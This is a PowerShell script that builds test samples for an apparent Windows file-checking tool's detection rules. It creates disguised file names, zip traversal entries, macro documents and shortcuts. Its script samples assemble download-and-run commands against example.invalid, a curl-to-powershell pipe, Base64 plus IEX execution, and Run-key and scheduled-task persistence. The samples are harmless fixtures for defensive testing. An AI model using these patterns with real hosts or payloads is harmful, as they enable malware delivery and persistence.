# gen-rulewriter.ps1 - positive file samples written by the rule author (Windows PowerShell 5.1).
#
# New-PcgFileSamplesRuleWriter -Dir <folder>
#   Builds every sample under Dir and returns an array of
#   @{ id; file; expect_rule; expect_min_verdict; author = 'rulewriter'; options = @{ } }
# options (all optional, read by tests\t_file_samples.ps1):
#   MaxReadBytes, SignatureTimeoutMs, TimeBudgetMs  -> passed to Invoke-PcgFileCheck
#   WatchDirs (string[])     -> written as watch_dirs into a temporary config.json
#   LockFile ($true)         -> the file is held open with FileShare.None during the check
#   InMemoryName + InMemoryBytes -> checked with Invoke-PcgFileCheckBytes; file is $null
#                               (used for the antivirus test string, which never goes to disk)
# Risky-looking text is assembled from fragments at run time. Every sample is
# harmless: example.invalid / example.com addresses, echo/notepad commands.
# Nothing is ever executed.
# This file must stay pure ASCII.

. (Join-Path $PSScriptRoot 'samplelib.ps1')

function New-PcgRwSample {
    param([string]$Id, $File, [string]$Rule, [string]$Min, [hashtable]$Options = @{})
    return @{ id = $Id; file = $File; expect_rule = $Rule; expect_min_verdict = $Min; author = 'rulewriter'; options = $Options }
}

function New-PcgFileSamplesRuleWriter {
    param([Parameter(Mandatory = $true)][string]$Dir)
    New-Item -ItemType Directory -Force -Path $Dir | Out-Null
    $s = New-Object 'System.Collections.Generic.List[object]'
    $nl = "`r`n"
    $rlo = [string][char]0x202E
    $lri = [string][char]0x2066
    $lrm = [string][char]0x200E
    $dq = [string][char]34

    # ---------- Mark of the Web ----------
    $p = Write-PcgTestText -Path (Join-Path $Dir 'motw-note.txt') -Text ('hello' + $nl)
    Set-PcgTestZoneId -Path $p -ZoneId 3 -HostUrl 'https://downloads.example.com/files/motw-note.txt'
    $s.Add((New-PcgRwSample 'rw-motw01-zone3' $p 'F-MOTW-01' 'safe'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'motw-intranet.csv') -Text ('a,b' + $nl + '1,2' + $nl)
    Set-PcgTestZoneId -Path $p -ZoneId 1
    $s.Add((New-PcgRwSample 'rw-motw01-zone1-nourl' $p 'F-MOTW-01' 'safe'))

    $watch = Join-Path $Dir 'watch'
    $p = Write-PcgTestText -Path (Join-Path $watch 'no-mark.txt') -Text ('plain' + $nl)
    $s.Add((New-PcgRwSample 'rw-motw02-watchdir' $p 'F-MOTW-02' 'safe' @{ WatchDirs = @($watch) }))
    $p = Write-PcgTestBytes -Path (Join-Path $watch 'no-mark.png') -Bytes (New-PcgTestImageBytes -Format 'png')
    $s.Add((New-PcgRwSample 'rw-motw02-watchdir-png' $p 'F-MOTW-02' 'safe' @{ WatchDirs = @($watch) }))

    # ---------- signatures ----------
    $p = New-PcgTestTamperedExe -Dest (Join-Path $Dir 'tampered-signed.exe')
    if ($null -ne $p) { $s.Add((New-PcgRwSample 'rw-sig01-hashmismatch' $p 'F-SIG-01' 'danger')) }
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'unsigned-tool.exe') -Bytes (New-PcgTestPeHeaderBytes)
    $s.Add((New-PcgRwSample 'rw-sig02-pe-header' $p 'F-SIG-02' 'caution'))
    $pe = New-PcgTestPeHeaderBytes
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'unsigned-setup.scr') -Bytes $pe
    $s.Add((New-PcgRwSample 'rw-sig02-scr' $p 'F-SIG-02' 'caution'))
    $s.Add((New-PcgRwSample 'rw-sig03-notepad' (Join-Path $env:SystemRoot 'System32\notepad.exe') 'F-SIG-03' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'slow-signature.exe') -Bytes (New-PcgTestPeHeaderBytes)
    $s.Add((New-PcgRwSample 'rw-sig04-timeout' $p 'F-SIG-04' 'caution' @{ SignatureTimeoutMs = 0 }))

    # ---------- names ----------
    $p = Write-PcgTestText -Path (Join-Path $Dir 'invoice.pdf.exe') -Text ('not a program' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext01-pdf-exe' $p 'F-EXT-01' 'danger'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'holiday-photo.jpg.scr') -Text ('not a program' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext01-jpg-scr' $p 'F-EXT-01' 'danger'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'Report.DOCX.js') -Text ('WScript.Echo(1);' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext01-docx-js-upper' $p 'F-EXT-01' 'danger'))

    $p = Write-PcgTestText -Path (Join-Path $Dir ('invoice' + $rlo + 'fdp.exe')) -Text ('x' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext02-rlo' $p 'F-EXT-02' 'danger'))
    $p = Write-PcgTestText -Path (Join-Path $Dir ('song' + $lri + 'list.txt')) -Text ('x' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext02-lri' $p 'F-EXT-02' 'danger'))
    $p = Write-PcgTestText -Path (Join-Path $Dir ('memo' + $lrm + '.txt')) -Text ('x' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext02-lrm' $p 'F-EXT-02' 'danger'))
    # FC-04 zero-width characters (R3+R4 final: U+200C / U+200D are in too).
    foreach ($zw in @(@('200b', 0x200B), @('200c', 0x200C), @('200d', 0x200D), @('2060', 0x2060), @('feff', 0xFEFF))) {
        $p = Write-PcgTestText -Path (Join-Path $Dir ('lecture' + [string][char]$zw[1] + 'notes.txt')) -Text ('x' + $nl)
        $s.Add((New-PcgRwSample ('rw-ext02-zw-' + $zw[0]) $p 'F-EXT-02' 'danger'))
    }

    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'report.pdf') -Bytes (New-PcgTestPeHeaderBytes)
    $s.Add((New-PcgRwSample 'rw-ext03-pdf-is-pe' $p 'F-EXT-03' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'photo.jpg') -Bytes (New-PcgTestLnkBytes -Target 'C:\Windows\System32\notepad.exe')
    $s.Add((New-PcgRwSample 'rw-ext03-jpg-is-lnk' $p 'F-EXT-03' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'readme.txt') -Bytes (New-PcgTestPeHeaderBytes)
    $s.Add((New-PcgRwSample 'rw-ext03-txt-is-pe' $p 'F-EXT-03' 'danger'))
    # Container families behind a harmless-looking extension (FC-05, after the
    # independent-verification miss): zip of a program named .png, MZ named
    # .jpg, an OLE compound file named .pdf.
    $scrName = 'set' + 'up.' + 's' + 'cr'
    $hello = (New-Object System.Text.UTF8Encoding($false)).GetBytes('hello')
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'photo.png') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = $scrName; Data = $hello }))
    $s.Add((New-PcgRwSample 'rw-ext03-png-is-zip' $p 'F-EXT-03' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'holiday.jpg') -Bytes (New-PcgTestPeHeaderBytes)
    $s.Add((New-PcgRwSample 'rw-ext03-jpg-is-pe' $p 'F-EXT-03' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'statement.pdf') -Bytes (New-PcgTestCfbBytes)
    $s.Add((New-PcgRwSample 'rw-ext03-pdf-is-ole' $p 'F-EXT-03' 'danger'))

    $p = Write-PcgTestText -Path (Join-Path $Dir 'installer.msi') -Text ('not an installer' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext04-msi' $p 'F-EXT-04' 'caution'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'shortcut.url') -Text ('[InternetShortcut]' + $nl + 'URL=https://www.example.com/' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext04-url' $p 'F-EXT-04' 'caution'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'budget.xlsm') -Text ('placeholder' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext04-xlsm' $p 'F-EXT-04' 'caution'))

    $p = Write-PcgTestText -Path (Join-Path $Dir ('report.pdf' + (' ' * 6) + '.exe')) -Text ('x' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext05-spaces' $p 'F-EXT-05' 'danger'))
    $p = Write-PcgTestText -Path (Join-Path $Dir ('notes' + ([string][char]0x3164 * 4) + '.cmd')) -Text ('echo hello' + $nl)
    $s.Add((New-PcgRwSample 'rw-ext05-hangul-filler' $p 'F-EXT-05' 'danger'))

    # ---------- zip ----------
    $txt = (New-Object System.Text.UTF8Encoding($false)).GetBytes('hello')
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'tools.zip') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = 'readme.txt'; Data = $txt }, @{ Name = 'bin/setup.exe'; Data = $txt }))
    $s.Add((New-PcgRwSample 'rw-arc01-exe-inside' $p 'F-ARC-01' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'docs.zip') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = 'Document.lnk'; Data = $txt }))
    $s.Add((New-PcgRwSample 'rw-arc01-lnk-inside' $p 'F-ARC-01' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'invoice.zip') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = 'invoice.pdf.exe'; Data = $txt }))
    $s.Add((New-PcgRwSample 'rw-arc02-double-ext' $p 'F-ARC-02' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'pics.zip') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = ('pic' + $rlo + 'gpj.scr'); Data = $txt }))
    $s.Add((New-PcgRwSample 'rw-arc02-rlo' $p 'F-ARC-02' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'slip.zip') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = '../../outside.txt'; Data = $txt }))
    $s.Add((New-PcgRwSample 'rw-arc03-dotdot' $p 'F-ARC-03' 'danger'))
    $drive = ([string][char]0x44) + ':'
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'drive.zip') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = ($drive + 'note.txt'); Data = $txt }, @{ Name = '/abs/note2.txt'; Data = $txt }))
    $s.Add((New-PcgRwSample 'rw-arc03-drive-abs' $p 'F-ARC-03' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'locked.zip') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = 'secret.txt'; Data = $txt; Flags = 1 }))
    $s.Add((New-PcgRwSample 'rw-arc04-encrypted' $p 'F-ARC-04' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'bomb.zip') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = 'big.bin'; Data = $txt; DeclaredComp = 20000; DeclaredUncomp = 20000000 }))
    $s.Add((New-PcgRwSample 'rw-arc04-ratio' $p 'F-ARC-04' 'caution'))
    # Small but extreme entry: 600:1 and 120 KB unpacked (>= 500:1 and >= 64 KiB).
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'small-bomb.zip') -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = 'pad.bin'; Data = $txt; DeclaredComp = 200; DeclaredUncomp = 120000 }))
    $s.Add((New-PcgRwSample 'rw-arc04-ratio-small-entry' $p 'F-ARC-04' 'caution'))

    # FC-07 Windows special names in entry names -> F-ARC-03
    $special = @(
        @('rw-arc03-reserved-aux-ext', 'aux.txt'),
        @('rw-arc03-reserved-con-targz', 'docs/Con.tar.gz'),
        @('rw-arc03-reserved-lpt1-folder', 'lpt1/readme.txt'),
        @('rw-arc03-reserved-com-super', ('COM' + [string][char]0x00B9 + '.log')),
        @('rw-arc03-ads-colon', ('notes.txt' + ':' + 'hidden')),
        @('rw-arc03-trailing-dot', 'report.txt.'),
        @('rw-arc03-trailing-space-folder', 'photos /cover.txt')
    )
    $k = 0
    foreach ($sp in $special) {
        $k++
        $p = Write-PcgTestBytes -Path (Join-Path $Dir ('special-' + $k + '.zip')) -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = 'readme.txt'; Data = $txt }, @{ Name = $sp[1]; Data = $txt }))
        $s.Add((New-PcgRwSample $sp[0] $p 'F-ARC-03' 'danger'))
    }
    # FC-07 bidi / zero-width characters in entry names (file or folder) -> F-ARC-02
    foreach ($zw in @(@('200b', 0x200B, 'file'), @('200c', 0x200C, 'folder'), @('200d', 0x200D, 'file'), @('2060', 0x2060, 'folder'), @('feff', 0xFEFF, 'file'))) {
        $ch = [string][char]$zw[1]
        $entry = 'docs/sum' + $ch + 'mary.txt'
        if ($zw[2] -eq 'folder') { $entry = 'do' + $ch + 'cs/summary.txt' }
        $p = Write-PcgTestBytes -Path (Join-Path $Dir ('zw-' + $zw[0] + '.zip')) -Bytes (New-PcgTestZipBytes -Entries @(@{ Name = $entry; Data = $txt }))
        $s.Add((New-PcgRwSample ('rw-arc02-zw-' + $zw[0] + '-' + $zw[2]) $p 'F-ARC-02' 'danger'))
    }

    # ---------- containers not opened ----------
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'archive.7z') -Bytes ([byte[]](0x37, 0x7A, 0xBC, 0xAF, 0x27, 0x1C, 0, 4) + (New-Object byte[] 64))
    $s.Add((New-PcgRwSample 'rw-arc06-7z' $p 'F-ARC-06' 'unknown'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'archive.rar') -Bytes ([byte[]](0x52, 0x61, 0x72, 0x21, 0x1A, 0x07, 0x01, 0x00) + (New-Object byte[] 64))
    $s.Add((New-PcgRwSample 'rw-arc06-rar5' $p 'F-ARC-06' 'unknown'))

    # ---------- disk images (R4) ----------
    $p = New-PcgTestImapiIso -Dir $Dir -Name 'holiday-photos.iso' -Files ([ordered]@{ 'readme.txt' = 'hello'; 'photos.lnk' = 'not a real shortcut'; 'viewer.exe' = 'not a program' }) -FileSystems 3
    if ($null -ne $p) { $s.Add((New-PcgRwSample 'rw-arc05-imapi-joliet' $p 'F-ARC-05' 'danger')) }
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'invoice-scan.img') -Bytes (New-PcgTestIsoBytes -Files @('readme.txt') -SubDir 'docs' -SubFiles @('open.bat'))
    $s.Add((New-PcgRwSample 'rw-arc05-subfolder-bat' $p 'F-ARC-05' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'delivery.iso') -Bytes (New-PcgTestIsoBytes -Files @('label.pdf', 'label.js'))
    $s.Add((New-PcgRwSample 'rw-arc05-root-js' $p 'F-ARC-05' 'danger'))
    $p = New-PcgTestImapiIso -Dir $Dir -Name 'udf-only.iso' -Files ([ordered]@{ 'readme.txt' = 'hello' }) -FileSystems 4
    if ($null -ne $p) { $s.Add((New-PcgRwSample 'rw-arc06-imapi-udf' $p 'F-ARC-06' 'unknown')) }
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'backup.img') -Bytes (New-PcgTestIsoBytes -UdfOnly)
    $s.Add((New-PcgRwSample 'rw-arc06-udf-descriptors' $p 'F-ARC-06' 'unknown'))

    # ---------- office documents (R4) ----------
    $tplType = 'attached' + 'Template'
    $settingsRels = New-PcgTestRelsXml -Rels @(@{ Id = 'rId1'; Type = $tplType; Target = ('https://templates.example.invalid/' + 'letter.dotm'); External = $true })
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'cv-template.docx') -Bytes (New-PcgTestOfficeBytes -Kind 'docx' -ExtraParts ([ordered]@{ 'word/settings.xml' = '<?xml version="1.0"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>'; 'word/_rels/settings.xml.rels' = $settingsRels }))
    $s.Add((New-PcgRwSample 'rw-off04-https-template' $p 'F-OFF-04' 'danger'))
    $otherRels = New-PcgTestRelsXml -Rels @(@{ Id = 'rId7'; Type = 'styles'; Target = 'styles.xml'; External = $false }, @{ Id = 'rId9'; Type = $tplType; Target = ('  http://192.0.2.10/' + 'normal.dotm'); External = $true })
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'minutes.docx') -Bytes (New-PcgTestOfficeBytes -Kind 'docx' -ExtraParts ([ordered]@{ 'word/_rels/document.xml.rels' = $otherRels }))
    $s.Add((New-PcgRwSample 'rw-off04-http-ip-in-document-rels' $p 'F-OFF-04' 'danger'))

    $cfbVba = New-PcgTestCfbBytes -WithVba
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'quarterly.doc') -Bytes $cfbVba
    $s.Add((New-PcgRwSample 'rw-off01-ole-vba-storage' $p 'F-OFF-01' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'orders.xls') -Bytes (New-PcgTestCfbBytes -WithVba -MainStream 'Workbook')
    $s.Add((New-PcgRwSample 'rw-off01-ole-xls' $p 'F-OFF-01' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'agenda.docm') -Bytes (New-PcgTestOfficeBytes -Kind 'docx' -ExtraParts ([ordered]@{ 'word/vbaProject.bin' = $cfbVba }))
    $s.Add((New-PcgRwSample 'rw-off01-ooxml-vbaproject' $p 'F-OFF-01' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'renamed.docx') -Bytes (New-PcgTestOfficeBytes -Kind 'docx' -ExtraParts ([ordered]@{ 'word/vbaProject.bin' = $cfbVba }))
    $s.Add((New-PcgRwSample 'rw-off01-vba-in-docx-name' $p 'F-OFF-01' 'caution'))

    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'report.docm') -Bytes (New-PcgTestOfficeBytes -Kind 'docx')
    $s.Add((New-PcgRwSample 'rw-off02-docm' $p 'F-OFF-02' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'deck.pptm') -Bytes (New-PcgTestOfficeBytes -Kind 'pptx')
    $s.Add((New-PcgRwSample 'rw-off02-pptm' $p 'F-OFF-02' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'Addin.XLAM') -Bytes (New-PcgTestOfficeBytes -Kind 'xlsx')
    $s.Add((New-PcgRwSample 'rw-off02-xlam-upper' $p 'F-OFF-02' 'caution'))

    # FC-10 embedded objects (F-OFF-05 caution, F-OFF-06 danger). Payloads are
    # a few bytes of data; executable-looking names are built from fragments.
    $nativeName = ([string][char]1) + 'Ole10' + 'Native'
    $exeName = 'invoice' + '.e' + 'xe'
    $jsName = 'readme' + '.j' + 's'
    $txtNative = New-PcgTestOle10NativeBytes -Label 'notes.txt' -SourcePath 'C:\Users\<USER>\notes.txt' -TempPath 'C:\Temp\notes.txt' -Payload $txt
    $exeNative = New-PcgTestOle10NativeBytes -Label $exeName -SourcePath ('C:\Users\<USER>\' + $exeName) -TempPath ('C:\Temp\' + $exeName) -Payload $txt
    $mzNative = New-PcgTestOle10NativeBytes -Label 'photo.jpg' -SourcePath 'C:\photo.jpg' -TempPath 'C:\Temp\photo.jpg' -Payload ([byte[]](0x4D, 0x5A) + $txt)
    $bigExeNative = New-PcgTestOle10NativeBytes -Label $jsName -SourcePath ('C:\' + $jsName) -TempPath ('C:\Temp\' + $jsName) -Payload (New-Object byte[] 6000)
    $oleBin = { param([byte[]]$Native) return , (New-PcgTestCfbTreeBytes -Nodes @(@{ Name = $nativeName; Type = 2; Parent = 0; Data = $Native })) }
    $poolDoc = {
        param([byte[]]$Native, [string]$Main = 'WordDocument', [string]$Pool = 'ObjectPool')
        return , (New-PcgTestCfbTreeBytes -Nodes @(
            @{ Name = $Main; Type = 2; Parent = 0; Data = (New-Object byte[] 4200) },
            @{ Name = $Pool; Type = 1; Parent = 0 },
            @{ Name = '_1700000001'; Type = 1; Parent = 2 },
            @{ Name = ([string][char]1 + 'CompObj'); Type = 2; Parent = 3; Data = (New-Object byte[] 76) },
            @{ Name = $nativeName; Type = 2; Parent = 3; Data = $Native }))
    }
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'with-object.docx') -Bytes (New-PcgTestOfficeBytes -Kind 'docx' -ExtraParts ([ordered]@{ 'word/embeddings/oleObject1.bin' = (& $oleBin $txtNative) }))
    $s.Add((New-PcgRwSample 'rw-off05-docx-oleobject' $p 'F-OFF-05' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'with-sheet.pptx') -Bytes (New-PcgTestOfficeBytes -Kind 'pptx' -ExtraParts ([ordered]@{ 'ppt/embeddings/Microsoft_Excel_Worksheet.xlsx' = (New-PcgTestOfficeBytes -Kind 'xlsx') }))
    $s.Add((New-PcgRwSample 'rw-off05-pptx-embedded-xlsx' $p 'F-OFF-05' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'pool.doc') -Bytes (& $poolDoc $txtNative)
    $s.Add((New-PcgRwSample 'rw-off05-doc-objectpool' $p 'F-OFF-05' 'caution'))

    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'package-exe.docx') -Bytes (New-PcgTestOfficeBytes -Kind 'docx' -ExtraParts ([ordered]@{ 'word/embeddings/oleObject1.bin' = (& $oleBin $exeNative) }))
    $s.Add((New-PcgRwSample 'rw-off06-docx-native-exe-name' $p 'F-OFF-06' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'package-mz.pptx') -Bytes (New-PcgTestOfficeBytes -Kind 'pptx' -ExtraParts ([ordered]@{ 'ppt/embeddings/oleObject2.bin' = (& $oleBin $mzNative) }))
    $s.Add((New-PcgRwSample 'rw-off06-pptx-native-mz-payload' $p 'F-OFF-06' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'raw-member.xlsx') -Bytes (New-PcgTestOfficeBytes -Kind 'xlsx' -ExtraParts ([ordered]@{ ('xl/embeddings/' + $exeName) = $txt }))
    $s.Add((New-PcgRwSample 'rw-off06-xlsx-member-exe-name' $p 'F-OFF-06' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'pool-exe.doc') -Bytes (& $poolDoc $exeNative)
    $s.Add((New-PcgRwSample 'rw-off06-doc-pool-exe-mini' $p 'F-OFF-06' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'mbd-js.xls') -Bytes (& $poolDoc $bigExeNative 'Workbook' 'MBD00A1B2C3')
    $s.Add((New-PcgRwSample 'rw-off06-xls-mbd-js-regular-sectors' $p 'F-OFF-06' 'danger'))

    # F-OFF-03 needs the optional Python module: fixtures come from
    # py\build_fixtures.py and the samples are skipped (not failed) without Python.
    $pyDir = Join-Path $Dir 'pyfx'
    [void](New-PcgTestPyFixtures -OutDir $pyDir)
    $s.Add((New-PcgRwSample 'rw-off03-doc-open-shell' (Join-Path $pyDir 'auto_shell.doc') 'F-OFF-03' 'danger' @{ requires_python = $true }))
    $s.Add((New-PcgRwSample 'rw-off03-xlsm-download' (Join-Path $pyDir 'auto_download.xlsm') 'F-OFF-03' 'danger' @{ requires_python = $true }))
    $s.Add((New-PcgRwSample 'rw-off03-doc-split-strings' (Join-Path $pyDir 'obf_split.doc') 'F-OFF-03' 'danger' @{ requires_python = $true }))

    # ---------- scripts (fragments only) ----------
    $iwr = 'Invoke-' + 'WebRequest'
    $sp = 'Start-' + 'Process'
    $p = Write-PcgTestText -Path (Join-Path $Dir 'fetch.ps1') -Text (
        '$p = Join-Path $env:TEMP ' + "'tool.txt'" + $nl +
        $iwr + " -Uri 'https://example.invalid/tool.txt' -OutFile `$p" + $nl +
        $sp + ' $p' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr01-ps1' $p 'F-SCR-01' 'danger'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'fetch.vbs') -Text (
        'Set h = CreateObject(' + $dq + 'MSXML2.' + 'XMLHTTP' + $dq + ')' + $nl +
        'h.Open ' + $dq + 'GET' + $dq + ', ' + $dq + 'https://example.invalid/a.txt' + $dq + ', False' + $nl +
        'Set w = CreateObject(' + $dq + 'WScript.' + 'Shell' + $dq + ')' + $nl +
        'w.Run(' + $dq + 'notepad.exe' + $dq + ')' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr01-vbs' $p 'F-SCR-01' 'danger'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'setup.cmd') -Text (
        '@echo off' + $nl + 'cur' + 'l -s https://example.invalid/x.txt | po' + 'wershell -' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr01-pipe' $p 'F-SCR-01' 'danger'))

    $b64 = ConvertTo-PcgTestBase64Utf16 -Text "Write-Output 'hello from a harmless sample'"
    $p = Write-PcgTestText -Path (Join-Path $Dir 'encoded.bat') -Text ('@echo off' + $nl + 'power' + 'shell -NoProfile -e' + 'nc ' + $b64 + $nl)
    $s.Add((New-PcgRwSample 'rw-scr02-enc' $p 'F-SCR-02' 'danger'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'decode.ps1') -Text (
        '$t = [Text.Encoding]::Unicode.GetString([Convert]::From' + 'Base64String(' + "'" + $b64 + "'" + '))' + $nl +
        'I' + 'EX $t' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr02-frombase64' $p 'F-SCR-02' 'danger'))

    $p = Write-PcgTestText -Path (Join-Path $Dir 'policy.ps1') -Text ('Set-Execution' + 'Policy -Scope Process -ExecutionPolicy By' + 'pass' + $nl + 'Write-Output 1' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr03-policy' $p 'F-SCR-03' 'caution'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'hidden.bat') -Text ('@echo off' + $nl + 'power' + 'shell -NoProfile -Window' + 'Style Hid' + 'den -Command "Get-Date"' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr03-hidden' $p 'F-SCR-03' 'caution'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'quiet.vbs') -Text ('Set w = CreateObject(' + $dq + 'WScript.' + 'Shell' + $dq + ')' + $nl + 'w.Run ' + $dq + 'notepad.exe' + $dq + ', 0, False' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr03-run0' $p 'F-SCR-03' 'caution'))

    $p = Write-PcgTestText -Path (Join-Path $Dir 'autorun.bat') -Text ('reg add HKCU\Software\Microsoft\Windows\Current' + 'Version\Run /v Sample /d notepad.exe /f' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr04-runkey' $p 'F-SCR-04' 'caution'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'task.cmd') -Text ('schtasks /Cre' + 'ate /SC ONLOGON /TN Sample /TR notepad.exe' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr04-schtasks' $p 'F-SCR-04' 'caution'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'task.ps1') -Text ('$a = New-ScheduledTask' + 'Action -Execute notepad.exe' + $nl + 'Register-Scheduled' + 'Task -TaskName Sample -Action $a' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr04-register' $p 'F-SCR-04' 'caution'))

    $p = Write-PcgTestText -Path (Join-Path $Dir 'shell.vbs') -Text ('Set w = CreateObject(' + $dq + 'WScript.' + 'Shell' + $dq + ')' + $nl + 'w.Popup ' + $dq + 'hello' + $dq + $nl)
    $s.Add((New-PcgRwSample 'rw-scr05-wscript' $p 'F-SCR-05' 'caution'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'open.js') -Text ('var a = new Active' + 'XObject(' + $dq + 'Shell.' + 'Application' + $dq + ');' + $nl + 'a.Shell' + 'Execute(' + $dq + 'notepad.exe' + $dq + ');' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr05-shellexecute' $p 'F-SCR-05' 'caution'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'help.hta') -Text ('<html><head><title>x</title></head><body>ms' + 'hta sample text</body></html>' + $nl)
    $s.Add((New-PcgRwSample 'rw-scr05-mshta-word' $p 'F-SCR-05' 'caution'))

    # ---------- shortcuts ----------
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'Notes.lnk') -Bytes (New-PcgTestLnkBytes -Target 'C:\Windows\System32\notepad.exe')
    $s.Add((New-PcgRwSample 'rw-lnk01-notepad' $p 'F-LNK-01' 'caution'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'Invoice.lnk') -Bytes (New-PcgTestLnkBytes -Target 'C:\Windows\System32\cmd.exe' -Arguments '/c echo hello' -ShowCommand 7)
    $s.Add((New-PcgRwSample 'rw-lnk02-cmd' $p 'F-LNK-02' 'danger'))
    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'Photo.lnk') -Bytes (New-PcgTestLnkBytes -Target 'C:\Windows\System32\notepad.exe' -EnvTarget '%windir%\System32\WindowsPowerShell\v1.0\powershell.exe' -Arguments '-NoProfile -Command Get-Date')
    $s.Add((New-PcgRwSample 'rw-lnk02-envblock' $p 'F-LNK-02' 'danger'))

    # ---------- hash, test string, read problems ----------
    $p = Write-PcgTestText -Path (Join-Path $Dir 'hash-me.txt') -Text ('fingerprint' + $nl)
    $s.Add((New-PcgRwSample 'rw-hash01-text' $p 'F-HASH-01' 'safe'))

    $eicar = -join @('X5O!P%@AP', '[4\PZX54(P^)7CC)7}', '$EIC', 'AR-STANDARD-ANTI', 'VIRUS-TEST-FILE!', '$H+H*')
    $s.Add((New-PcgRwSample 'rw-test01-memory' $null 'F-TEST-01' 'danger' @{ InMemoryName = 'av-test.com'; InMemoryBytes = ([System.Text.Encoding]::ASCII.GetBytes($eicar)) }))

    $p = Write-PcgTestBytes -Path (Join-Path $Dir 'empty.txt') -Bytes (New-Object byte[] 0)
    $s.Add((New-PcgRwSample 'rw-gen01-empty' $p 'F-GEN-01' 'unknown'))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'in-use.txt') -Text ('busy' + $nl)
    $s.Add((New-PcgRwSample 'rw-gen01-locked' $p 'F-GEN-01' 'unknown' @{ LockFile = $true }))
    $p = Write-PcgTestText -Path (Join-Path $Dir 'long.txt') -Text (('line of text' + $nl) * 400)
    $s.Add((New-PcgRwSample 'rw-gen02-readcap' $p 'F-GEN-02' 'unknown' @{ MaxReadBytes = 1024 }))
